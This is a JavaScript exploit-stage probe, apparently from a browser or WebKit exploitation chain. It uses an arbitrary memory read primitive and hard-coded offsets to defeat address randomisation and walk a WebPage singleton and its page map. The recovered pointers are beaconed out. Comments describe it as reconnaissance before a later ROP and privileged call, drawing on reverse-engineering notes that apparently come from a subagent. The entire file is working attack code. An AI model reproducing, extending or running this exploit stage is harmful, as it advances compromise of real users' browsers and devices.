// probe463 — ARW-only recon of the WebPage singleton chain (no privileged call).
// RE (research/subagent_webpage_re_1400.md):
//   base = targets.ap - 0x3145ab0
//   WP = *(base+0x336e268); conn = *(WP+0x20); map = *(WP+0x78)
//   map entries {u64 pageID, u64 WebPage*}; WebPage vtable = base+0x31bc320
// This probe reads and validates, and beacons the pageID/WebPage* candidates.
// No ROP, no sender call: purely read-only for the next step.
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, C = 0, ro = 0, fd = -1;
let base = 0n;
function poc_prepare() {
  globalThis.POC_ROUNDS = 2;
  globalThis.PROBE_OUTPUTS = [];
  try {
    const t = native_context.targets;
    base = BigInt.asUintN(64, BigInt(t.ap)) - 0x3145ab0n;
    const wp = BigInt.asUintN(64, read64(Number(base + 0x336e268n)));
    const conn = BigInt.asUintN(64, read64(Number(wp + 0x20n)));
    const map = BigInt.asUintN(64, read64(Number(wp + 0x78n)));
    let mask = 0;
    try { mask = Number(BigInt.asUintN(32, read64(Number(map - 8n)))) & 0xffff; } catch (e) {}
    const vt = base + 0x31bc320n;
    const pages = [];
    for (let i = 0; i <= mask && i < 0x400; i++) {
      try {
        const key = BigInt.asUintN(64, read64(Number(map + BigInt(i * 16))));
        if (key === 0n || key === 0xffffffffffffffffn) continue;
        const val = BigInt.asUintN(64, read64(Number(map + BigInt(i * 16 + 8))));
        if (val < 0x1000n) continue;
        const v = BigInt.asUintN(64, read64(Number(val)));
        if (v === vt) pages.push(`0x${key.toString(16)}:0x${val.toString(16)}`);
        else if (pages.length < 8) pages.push(`?0x${key.toString(16)}:0x${val.toString(16)}:0x${v.toString(16)}`);
      } catch (e) {}
    }
    beacon('P463', `base=0x${base.toString(16)}|wp=0x${wp.toString(16)}|conn=0x${conn.toString(16)}|map=0x${map.toString(16)}|mask=${mask}|pages=${pages.join(',') || 'none'}`);
  } catch (e) {
    beacon('P463', `err=${String(e)}`);
  }
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ address: t.errno_fn, args: [], tag: 'errno' }];
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() { return false; }
function poc_finish() {}
